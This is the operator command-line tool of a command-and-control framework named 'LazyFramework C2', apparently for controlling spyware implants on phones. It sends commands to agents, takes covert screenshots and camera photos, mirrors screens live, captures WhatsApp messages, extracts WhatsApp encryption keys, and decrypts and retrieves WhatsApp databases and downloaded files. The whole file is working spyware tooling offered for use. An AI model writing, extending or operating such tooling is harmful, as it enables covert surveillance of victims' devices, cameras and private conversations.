        print(f"{filename:<45} {size_str:<12} {modified:<22}")
        if has_messages:
            msg_size = format_file_size(os.path.getsize(messages_file))
            print_dim(f"    └─ Messages file: {os.path.basename(messages_file)} ({msg_size})")
    
    print(f"\n{Colors.GREEN}Total: {len(files)} databases ({format_file_size(total_size)}){Colors.ENDC}\n")

def cmd_wa_decrypted_get(args):
    """Get decrypted WhatsApp database"""
    decrypted_dir = 'whatsapp_decrypted'
    if not os.path.exists(decrypted_dir):
        print_error("No decrypted databases directory")
        return
    
    pattern = f"{decrypted_dir}/{args.agent_id}_decrypted_*.db"
    files = glob.glob(pattern)
    
    if not files:
        print_error(f"No decrypted databases for agent {args.agent_id}")
        return
    
    if args.index is not None:
        if args.index < 0 or args.index >= len(files):
            print_error(f"Index out of range (0-{len(files)-1})")
            return
        files = [sorted(files, reverse=True)[args.index]]
    
    for f in files:
        filename = os.path.basename(f)
        output = args.output or filename
        shutil.copy2(f, output)
        print_success(f"Database saved: {output} ({format_file_size(os.path.getsize(output))})")
        
        messages_file = f.replace('.db', '_messages.txt')
        if os.path.exists(messages_file):
            msg_output = output.replace('.db', '_messages.txt')
            shutil.copy2(messages_file, msg_output)
            print_success(f"Messages saved: {msg_output}")

# ==================== WHATSAPP INFO COMMANDS ====================

def cmd_wa_info_list(args):
    """List WhatsApp info files"""
    print_header(f"📋 WhatsApp Info for {args.agent_id}")
    
    info_dir = 'whatsapp_info'
    if not os.path.exists(info_dir):
        print_warning("No WhatsApp info directory")
        return
    
    pattern = f"{info_dir}/{args.agent_id}_info_*.json"
    files = glob.glob(pattern)
    
    if not files:
        print_warning(f"No WhatsApp info for agent {args.agent_id}")
        return
    
    print(f"{Colors.CYAN}{'Filename':<45} {'Size':<12} {'Modified':<22}{Colors.ENDC}")
    print("-" * 80)
    
    for f in sorted(files, reverse=True):
        filename = os.path.basename(f)
        size = os.path.getsize(f)
        modified = datetime.fromtimestamp(os.path.getmtime(f)).strftime('%Y-%m-%d %H:%M:%S')
        size_str = format_file_size(size)
        print(f"{filename:<45} {size_str:<12} {modified:<22}")
    
    print()

def cmd_wa_info_show(args):
    """Show WhatsApp info content"""
    info_dir = 'whatsapp_info'
    if not os.path.exists(info_dir):
        print_error("No WhatsApp info directory")
        return
    
    pattern = f"{info_dir}/{args.agent_id}_info_*.json"
    files = glob.glob(pattern)
    
    if not files:
        print_error(f"No WhatsApp info for agent {args.agent_id}")
        return
    
    latest = max(files, key=os.path.getmtime)
    
    print_header(f"📋 WhatsApp Info for {args.agent_id}")
    
    try:
        with open(latest, 'r') as f:
            data = json.load(f)
            print(json.dumps(data, indent=2))
    except Exception as e:
        print_error(f"Error reading file: {e}")

# ==================== DATABASE COMMANDS ====================

def cmd_db_stats(args):
    """Show database statistics"""
    print_header("📊 C2 Server Statistics")
    
    stats = db_retry(get_stats)
    
    file_counts = {}
    for folder in ['photos', 'screenshots', 'downloads', 'whatsapp_messages', 'whatsapp_decrypted', 'whatsapp_info']:
        count = 0
        size = 0
        if os.path.exists(folder):
            for root, dirs, files in os.walk(folder):
                count += len(files)
                for f in files:
                    size += os.path.getsize(os.path.join(root, f))
        file_counts[folder] = {'count': count, 'size': size}
    
    print(f"{Colors.BOLD}Database:{Colors.ENDC}")
    print(f"  Connected Agents:    {Colors.GREEN}{stats['agents']}{Colors.ENDC}")
    print(f"  Pending Commands:    {Colors.YELLOW}{stats['pending_commands']}{Colors.ENDC}")
    print(f"  Total Results:       {Colors.BLUE}{stats['results']}{Colors.ENDC}")
    
    # Screenshot stats
    screenshot_count = 0
    screenshot_size = 0
    if os.path.exists('screenshots'):
        for f in glob.glob('screenshots/*_frame_*.jpg'):
            screenshot_count += 1
            screenshot_size += os.path.getsize(f)
    
    print(f"\n{Colors.BOLD}Screen Mirror:{Colors.ENDC}")
    print(f"  Screenshots:         {screenshot_count} files ({format_file_size(screenshot_size)})")
    
    print(f"\n{Colors.BOLD}Files:{Colors.ENDC}")
    for folder, info in file_counts.items():
        if info['count'] > 0:
            print(f"  {folder}:            {info['count']} files ({format_file_size(info['size'])})")
    
    total_size = sum([info['size'] for info in file_counts.values()])
    print(f"\n{Colors.BOLD}Total Storage: {Colors.GREEN}{format_file_size(total_size)}{Colors.ENDC}\n")

def cmd_db_cleanup(args):
    """Cleanup old data"""
    print_header("🧹 Database Cleanup")
    
    days = args.days or 30
    
    print_info(f"Deleting results older than {days} days...")
    db_retry(delete_old_results, days=days)
    
    deleted_files = 0
    deleted_size = 0
    for folder in ['photos', 'screenshots', 'downloads', 'whatsapp_messages', 'whatsapp_decrypted', 'whatsapp_info']:
        if os.path.exists(folder):
            now = datetime.now()
            for root, dirs, files in os.walk(folder):
                for f in files:
                    filepath = os.path.join(root, f)
                    mtime = datetime.fromtimestamp(os.path.getmtime(filepath))
                    if (now - mtime).days > days:
                        try:
                            deleted_size += os.path.getsize(filepath)
                            os.remove(filepath)
                            deleted_files += 1
                        except:
                            pass
    
    print_success(f"Cleanup completed!")
    print(f"  Deleted: {deleted_files} files ({format_file_size(deleted_size)})\n")

def cmd_db_export(args):
    """Export data to JSON"""
    print_header("📤 Export Data")
    
    data = {
        'agents': db_retry(get_agents, limit=10000),
        'results': db_retry(get_results, limit=10000),
        'exported_at': datetime.now().isoformat()
    }
    
    filename = args.output or f"c2_export_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
    
    with open(filename, 'w') as f:
        json.dump(data, f, indent=2, default=str)
    
    print_success(f"Exported to {filename}")
    print(f"  Agents: {len(data['agents'])}")
    print(f"  Results: {len(data['results'])}")
    print(f"  Size: {format_file_size(os.path.getsize(filename))}\n")

# ==================== DOWNLOAD COMMANDS ====================

def cmd_download_list(args):
    """List downloaded files"""
    print_header(f"💾 Downloads for {args.agent_id}")
    
    download_dir = 'downloads'
    if not os.path.exists(download_dir):
        print_warning("No downloads directory")
        return
    
    pattern = f"{download_dir}/{args.agent_id}_*"
    files = glob.glob(pattern)
    
    if not files:
        print_warning(f"No downloads for agent {args.agent_id}")
        return
    
    print(f"{Colors.CYAN}{'Filename':<45} {'Size':<12} {'Modified':<22}{Colors.ENDC}")
    print("-" * 80)
    
    total_size = 0
    for f in sorted(files, reverse=True):
        filename = os.path.basename(f)
        display_name = filename.replace(f"{args.agent_id}_", "")
        size = os.path.getsize(f)
        total_size += size
        modified = datetime.fromtimestamp(os.path.getmtime(f)).strftime('%Y-%m-%d %H:%M:%S')
        size_str = format_file_size(size)
        
        print(f"{display_name[:45]:<45} {size_str:<12} {modified:<22}")
    
    print(f"\n{Colors.GREEN}Total: {len(files)} files ({format_file_size(total_size)}){Colors.ENDC}\n")

def cmd_download_get(args):
    """Get downloaded file"""
    download_dir = 'downloads'
    if not os.path.exists(download_dir):
        print_error("No downloads directory")
        return
    
    pattern = f"{download_dir}/{args.agent_id}_*{args.filename}*"
    files = glob.glob(pattern)
    
    if not files:
        exact = os.path.join(download_dir, f"{args.agent_id}_{args.filename}")
        if os.path.exists(exact):
            files = [exact]
        else:
            print_error(f"No file found: {args.filename}")
            return
    
    for f in files:
        output = args.output or os.path.basename(f).replace(f"{args.agent_id}_", "")
        shutil.copy2(f, output)
        print_success(f"File saved: {output} ({format_file_size(os.path.getsize(output))})")

# ==================== INTERACTIVE MODE ====================

def interactive_mode():
    """Interactive CLI mode"""
    print_header("🎯 LazyFramework C2 - Interactive Mode")
    print("Type 'help' for commands, 'exit' to quit\n")
    
    commands = {
        'agents': 'List all agents',
        'agents show <id>': 'Show agent details',
        'command send <id> <cmd>': 'Send command to agent',
        'command list': 'List pending commands',
        'results <id>': 'List results for agent',
        'results show <id>': 'Show result details',
        'screenshot take <id>': 'Take screenshot',
        'screenshot list <id>': 'List screenshots',
        'camera snapshot <id>': 'Take camera photo',
        'camera list <id>': 'List photos',
        'wallpaper set <id> <image>': 'Set wallpaper',
        'mirror start <id>': 'Start screen mirror',
        'mirror stop <id>': 'Stop screen mirror',
        'mirror pause <id>': 'Pause screen mirror',
        'mirror resume <id>': 'Resume screen mirror',
        'mirror status <id>': 'Check mirror status',
        'mirror live <id>': 'View latest screenshot',
        'mirror watch <id>': 'Watch live updates',
        'wa start <id>': 'Start WhatsApp capture',
        'wa stop <id>': 'Stop WhatsApp capture',
        'wa dump <id>': 'Dump WhatsApp messages',
        'wa clear <id>': 'Clear WhatsApp buffer',
        'wa clear-files <id>': 'Clear WhatsApp files',
        'wa rotate <id>': 'Rotate messages (dump + clear)',
        'wa clean <id>': 'Clean old message files',
        'wa list <id>': 'List captured messages',
        'wa decrypt <id>': 'Decrypt WhatsApp database',
        'stats': 'Show statistics',
        'cleanup': 'Cleanup old data',
        'help': 'Show this help',
        'exit': 'Exit interactive mode'
    }
    
    while True:
        try:
            cmd = input(f"{Colors.BOLD}{Colors.GREEN}lazy> {Colors.ENDC}").strip()
            
            if not cmd:
                continue
            
            if cmd == 'exit':
                print_success("Goodbye!")
                break
            
            if cmd == 'help':
                print("\nAvailable Commands:")
                for k, v in commands.items():
                    print(f"  {Colors.CYAN}{k:<30}{Colors.ENDC} {v}")
                print()
                continue
            
            parts = cmd.split()
            if not parts:
                continue
            
            args_list = []
            if parts[0] == 'agents':
                if len(parts) > 1 and parts[1] == 'show':
                    args_list = ['agents', 'show', parts[2]]
                else:
                    args_list = ['agents', 'list']
            elif parts[0] == 'command':
                if len(parts) > 1 and parts[1] == 'send':
                    args_list = ['command', 'send', '-a', parts[2], '-c', ' '.join(parts[3:])]
                elif len(parts) > 1 and parts[1] == 'list':
                    args_list = ['command', 'list']
                else:
                    print_error("Usage: command send <agent_id> <command>")
                    continue
            elif parts[0] == 'results':
                if len(parts) > 1 and parts[1] == 'show':
                    args_list = ['results', 'show', parts[2]]
                elif len(parts) > 1:
                    args_list = ['results', 'list', '-a', parts[1]]
                else:
                    print_error("Usage: results <agent_id>")
                    continue
            elif parts[0] == 'screenshot':
                if len(parts) > 1:
                    if parts[1] == 'take':
                        args_list = ['screenshot', 'take', '-a', parts[2]]
                    elif parts[1] == 'list':
                        args_list = ['screenshot', 'list', '-a', parts[2]]
                    else:
                        args_list = ['screenshot', 'take', '-a', parts[1]]
                else:
                    print_error("Usage: screenshot <take|list> <agent_id>")
                    continue
            elif parts[0] == 'camera':
                if len(parts) > 1:
                    if parts[1] == 'snapshot':
                        args_list = ['camera', 'snapshot', '-a', parts[2]]
                    elif parts[1] == 'list':
                        args_list = ['camera', 'list', '-a', parts[2]]
                    else:
                        args_list = ['camera', 'snapshot', '-a', parts[1]]
                else:
                    print_error("Usage: camera <snapshot|list> <agent_id>")
                    continue
            elif parts[0] == 'wallpaper':
                if len(parts) > 1 and parts[1] == 'set':
                    args_list = ['wallpaper', 'set', '-a', parts[2], '-i', parts[3]]
                else:
                    print_error("Usage: wallpaper set <agent_id> <image>")
                    continue
            elif parts[0] == 'mirror':
                if len(parts) > 2:
                    action = parts[1]
                    if action in ['start', 'stop', 'pause', 'resume', 'status', 'live', 'watch']:
                        args_list = ['mirror', action, '-a', parts[2]]
                    else:
                        print_error(f"Unknown action: {action}")
                        continue
                else:
                    print_error("Usage: mirror <start|stop|pause|resume|status|live|watch> <agent_id>")
                    continue
            elif parts[0] == 'wa':
                if len(parts) > 2:
                    action = parts[1]
                    if action in ['start', 'stop', 'dump', 'stats', 'clear', 'list', 'show', 'backup-info', 'extract-key', 'decrypt-db']:
                        args_list = ['wa', action, '-a', parts[2]]
                    elif action == 'clear-files':
                        args_list = ['wa', 'clear-files', '-a', parts[2]]
                    elif action == 'rotate':
                        args_list = ['wa', 'rotate', '-a', parts[2]]
                    elif action == 'clean':
                        args_list = ['wa', 'clean', '-a', parts[2]]
                    elif action == 'decrypted-list':
                        args_list = ['wa', 'decrypted-list', '-a', parts[2]]
                    else:
                        print_error(f"Unknown action: {action}")
                        continue
                else:
                    print_error("Usage: wa <action> <agent_id>")
                    continue
            elif parts[0] == 'stats':
                args_list = ['db', 'stats']
            elif parts[0] == 'cleanup':
                args_list = ['db', 'cleanup']
            else:
                print_error(f"Unknown command: {parts[0]}")
                print("Type 'help' for available commands")
                continue
            
            sys.argv = ['cli.py'] + args_list
            main()
            
        except KeyboardInterrupt:
            print()
            print_success("Exited")
            break
        except Exception as e:
            print_error(f"Error: {e}")

# ==================== MAIN ====================

def main():
    parser = argparse.ArgumentParser(
        description='LazyFramework C2 CLI Management Tool',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  # Interactive Mode
  python c2-cli.py --interactive

  # Agents
  python c2-cli.py agents list
  python c2-cli.py agents show abc123

  # Commands
  python c2-cli.py command send -a abc123 -c GET_DEVICE_INFO
  python c2-cli.py command list

  # Results
  python c2-cli.py results list -a abc123
  python c2-cli.py results show 42

  # Screen Mirror
  python c2-cli.py mirror start -a abc123
  python c2-cli.py mirror status -a abc123
  python c2-cli.py mirror pause -a abc123
  python c2-cli.py mirror resume -a abc123
  python c2-cli.py mirror stop -a abc123
  python c2-cli.py mirror live -a abc123
  python c2-cli.py mirror watch -a abc123

  # Screenshots
  python c2-cli.py screenshot take -a abc123
  python c2-cli.py screenshot list -a abc123

  # Camera
  python c2-cli.py camera snapshot -a abc123
  python c2-cli.py camera list -a abc123

  # Wallpaper
  python c2-cli.py wallpaper set -a abc123 -i image.jpg

  # WhatsApp Capture
  python c2-cli.py wa start -a abc123
  python c2-cli.py wa stop -a abc123
  python c2-cli.py wa dump -a abc123
  python c2-cli.py wa clear -a abc123
  python c2-cli.py wa clear-files -a abc123
  python c2-cli.py wa rotate -a abc123
  python c2-cli.py wa clean -a abc123 --days 7
  python c2-cli.py wa list -a abc123
  python c2-cli.py wa show -a abc123

  # WhatsApp Decrypt
  python c2-cli.py wa backup-info -a abc123
  python c2-cli.py wa extract-key -a abc123
  python c2-cli.py wa decrypt-db -a abc123
  python c2-cli.py wa decrypted-list -a abc123

  # Database
  python c2-cli.py db stats
  python c2-cli.py db cleanup --days 30
  python c2-cli.py db export -o backup.json
        '''
    )
    
    parser.add_argument('--interactive', '-i', action='store_true', help='Interactive mode')
    
    subparsers = parser.add_subparsers(dest='category', help='Command category')
    
    # ==================== AGENTS ====================
    agents_parser = subparsers.add_parser('agents', help='Manage agents')
    agents_sub = agents_parser.add_subparsers(dest='action', required=True)
    
    agents_list = agents_sub.add_parser('list', help='List all agents')
    agents_list.set_defaults(func=cmd_agents_list)
    
    agents_show = agents_sub.add_parser('show', help='Show agent details')
    agents_show.add_argument('agent_id', help='Agent ID')
    agents_show.set_defaults(func=cmd_agents_show)
    
    # ==================== COMMAND ====================
    command_parser = subparsers.add_parser('command', help='Manage commands')
    command_sub = command_parser.add_subparsers(dest='action', required=True)
    
    command_send = command_sub.add_parser('send', help='Send command')
    command_send.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    command_send.add_argument('-c', '--command', help='Command to execute', required=True)
    command_send.set_defaults(func=cmd_command_send)
    
    command_list = command_sub.add_parser('list', help='List pending commands')
    command_list.set_defaults(func=cmd_command_list)
    
    command_history = command_sub.add_parser('history', help='Command history')
    command_history.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    command_history.set_defaults(func=cmd_command_history)
    
    # ==================== RESULTS ====================
    results_parser = subparsers.add_parser('results', help='Manage results')
    results_sub = results_parser.add_subparsers(dest='action', required=True)
    
    results_list = results_sub.add_parser('list', help='List results')
    results_list.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    results_list.add_argument('--limit', type=int, default=20, help='Number of results to show')
    results_list.set_defaults(func=cmd_results_list)
    
    results_show = results_sub.add_parser('show', help='Show result detail')
    results_show.add_argument('result_id', type=int, help='Result ID')
    results_show.set_defaults(func=cmd_results_show)
    
    results_export = results_sub.add_parser('export', help='Export result')
    results_export.add_argument('result_id', type=int, help='Result ID')
    results_export.add_argument('-o', '--output', help='Output filename')
    results_export.set_defaults(func=cmd_results_export)
    
    # ==================== MIRROR ====================
    mirror_parser = subparsers.add_parser('mirror', help='Screen mirror commands')
    mirror_sub = mirror_parser.add_subparsers(dest='action', required=True)
    
    mirror_start = mirror_sub.add_parser('start', help='Start screen mirror')
    mirror_start.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    mirror_start.set_defaults(func=cmd_mirror_start)
    
    mirror_stop = mirror_sub.add_parser('stop', help='Stop screen mirror')
    mirror_stop.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    mirror_stop.set_defaults(func=cmd_mirror_stop)
    
    mirror_pause = mirror_sub.add_parser('pause', help='Pause screen mirror')
    mirror_pause.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    mirror_pause.set_defaults(func=cmd_mirror_pause)
    
    mirror_resume = mirror_sub.add_parser('resume', help='Resume screen mirror')
    mirror_resume.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    mirror_resume.set_defaults(func=cmd_mirror_resume)
    
    mirror_status = mirror_sub.add_parser('status', help='Check mirror status')
    mirror_status.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    mirror_status.set_defaults(func=cmd_mirror_status)
    
    mirror_live = mirror_sub.add_parser('live', help='View latest screenshot')
    mirror_live.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    mirror_live.set_defaults(func=cmd_mirror_live)
    
    mirror_watch = mirror_sub.add_parser('watch', help='Watch live updates')
    mirror_watch.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    mirror_watch.set_defaults(func=cmd_mirror_watch)
    
    # ==================== SCREENSHOT ====================
    screenshot_parser = subparsers.add_parser('screenshot', help='Screenshot commands')
    screenshot_sub = screenshot_parser.add_subparsers(dest='action', required=True)
    
    screenshot_take = screenshot_sub.add_parser('take', help='Take screenshot')
    screenshot_take.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    screenshot_take.set_defaults(func=cmd_screenshot_take)
    
    screenshot_list = screenshot_sub.add_parser('list', help='List screenshots')
    screenshot_list.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    screenshot_list.set_defaults(func=cmd_screenshot_list)
    
    screenshot_get = screenshot_sub.add_parser('get', help='Get screenshot')
    screenshot_get.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    screenshot_get.add_argument('--index', type=int, help='Index of screenshot')
    screenshot_get.add_argument('-o', '--output', help='Output filename')
    screenshot_get.set_defaults(func=cmd_screenshot_get)
    
    # ==================== CAMERA ====================
    camera_parser = subparsers.add_parser('camera', help='Camera commands')
    camera_sub = camera_parser.add_subparsers(dest='action', required=True)
    
    camera_snapshot = camera_sub.add_parser('snapshot', help='Take photo')
    camera_snapshot.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    camera_snapshot.set_defaults(func=cmd_camera_snapshot)
    
    camera_list = camera_sub.add_parser('list', help='List photos')
    camera_list.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    camera_list.set_defaults(func=cmd_camera_list)
    
    # ==================== WALLPAPER ====================
    wallpaper_parser = subparsers.add_parser('wallpaper', help='Wallpaper commands')
    wallpaper_sub = wallpaper_parser.add_subparsers(dest='action', required=True)
    
    wallpaper_set = wallpaper_sub.add_parser('set', help='Set wallpaper')
    wallpaper_set.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    wallpaper_set.add_argument('-i', '--image', help='Image URL or file path', required=True)
    wallpaper_set.set_defaults(func=cmd_wallpaper_set)
    
    # ==================== WHATSAPP ====================
    wa_parser = subparsers.add_parser('wa', help='WhatsApp commands')
    wa_sub = wa_parser.add_subparsers(dest='action', required=True)
    
    # Capture
    wa_start = wa_sub.add_parser('start', help='Start WhatsApp capture')
    wa_start.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    wa_start.set_defaults(func=cmd_wa_start)
    
    wa_stop = wa_sub.add_parser('stop', help='Stop WhatsApp capture')
    wa_stop.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    wa_stop.set_defaults(func=cmd_wa_stop)
    
    wa_dump = wa_sub.add_parser('dump', help='Dump captured messages (clears buffer)')
    wa_dump.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    wa_dump.set_defaults(func=cmd_wa_dump)
    
    wa_stats = wa_sub.add_parser('stats', help='Get capture statistics')
    wa_stats.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    wa_stats.set_defaults(func=cmd_wa_stats)
    
    wa_clear = wa_sub.add_parser('clear', help='Clear captured messages buffer')
    wa_clear.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    wa_clear.set_defaults(func=cmd_wa_clear)
    
    wa_clear_files = wa_sub.add_parser('clear-files', help='Clear all WhatsApp message files')
    wa_clear_files.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    wa_clear_files.set_defaults(func=cmd_wa_clear_files)
    
    wa_rotate = wa_sub.add_parser('rotate', help='Rotate messages (dump + clear)')
    wa_rotate.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    wa_rotate.set_defaults(func=cmd_wa_rotate)
    
    wa_clean = wa_sub.add_parser('clean', help='Clean old message files')
    wa_clean.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    wa_clean.add_argument('--days', type=int, default=7, help='Keep files newer than N days')
    wa_clean.set_defaults(func=cmd_wa_clean)
    
    wa_list = wa_sub.add_parser('list', help='List captured message files')
    wa_list.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    wa_list.set_defaults(func=cmd_wa_list)
    
    wa_show = wa_sub.add_parser('show', help='Show captured messages')
    wa_show.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    wa_show.set_defaults(func=cmd_wa_show)
    
    # Decrypt
    wa_backup = wa_sub.add_parser('backup-info', help='Get backup info')
    wa_backup.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    wa_backup.set_defaults(func=cmd_wa_backup_info)
    
    wa_extract = wa_sub.add_parser('extract-key', help='Extract encryption key')
    wa_extract.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    wa_extract.set_defaults(func=cmd_wa_extract_key)
    
    wa_decrypt = wa_sub.add_parser('decrypt-db', help='Decrypt database')
    wa_decrypt.add_argument('-a', '--agent-id', help='Target agent ID', required=True)
    wa_decrypt.set_defaults(func=cmd_wa_decrypt_db)
    
    wa_decrypted_list = wa_sub.add_parser('decrypted-list', help='List decrypted databases')
    wa_decrypted_list.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    wa_decrypted_list.set_defaults(func=cmd_wa_decrypted_list)
    
    wa_decrypted_get = wa_sub.add_parser('decrypted-get', help='Get decrypted database')
    wa_decrypted_get.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    wa_decrypted_get.add_argument('--index', type=int, help='Index of database')
    wa_decrypted_get.add_argument('-o', '--output', help='Output filename')
    wa_decrypted_get.set_defaults(func=cmd_wa_decrypted_get)
    
    wa_info_list = wa_sub.add_parser('info-list', help='List info files')
    wa_info_list.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    wa_info_list.set_defaults(func=cmd_wa_info_list)
    
    wa_info_show = wa_sub.add_parser('info-show', help='Show info')
    wa_info_show.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    wa_info_show.set_defaults(func=cmd_wa_info_show)
    
    # ==================== DOWNLOADS ====================
    download_parser = subparsers.add_parser('download', help='Download commands')
    download_sub = download_parser.add_subparsers(dest='action', required=True)
    
    download_list = download_sub.add_parser('list', help='List downloads')
    download_list.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    download_list.set_defaults(func=cmd_download_list)
    
    download_get = download_sub.add_parser('get', help='Get download')
    download_get.add_argument('-a', '--agent-id', help='Agent ID', required=True)
    download_get.add_argument('filename', help='Filename to download')
    download_get.add_argument('-o', '--output', help='Output filename')
    download_get.set_defaults(func=cmd_download_get)
    
    # ==================== DATABASE ====================
    db_parser = subparsers.add_parser('db', help='Database operations')
    db_sub = db_parser.add_subparsers(dest='action', required=True)
    
    db_stats = db_sub.add_parser('stats', help='Show statistics')
    db_stats.set_defaults(func=cmd_db_stats)
    
    db_cleanup = db_sub.add_parser('cleanup', help='Cleanup old data')
    db_cleanup.add_argument('--days', type=int, default=30, help='Delete data older than N days')
    db_cleanup.set_defaults(func=cmd_db_cleanup)
    
    db_export = db_sub.add_parser('export', help='Export data')
    db_export.add_argument('-o', '--output', help='Output filename')
    db_export.set_defaults(func=cmd_db_export)
    
    # ==================== PARSE ARGS ====================
    args = parser.parse_args()
    
    if args.interactive:
        interactive_mode()
        return
    
    if not hasattr(args, 'func'):
        parser.print_help()
        sys.exit(0)
    
    try:
        args.func(args)
    except KeyboardInterrupt:
        print("\nInterrupted")
        sys.exit(0)
    except sqlite3.OperationalError as e:
        if 'database is locked' in str(e):
            print_error("❌ Database is locked! Please wait and try again.")
            print_info("Tip: Make sure c2-server.py is running")
            sys.exit(1)
        else:
            print_error(str(e))
            sys.exit(1)
    except Exception as e:
        print_error(str(e))
        import traceback
        traceback.print_exc()
        sys.exit(1)

if __name__ == '__main__':
    main()
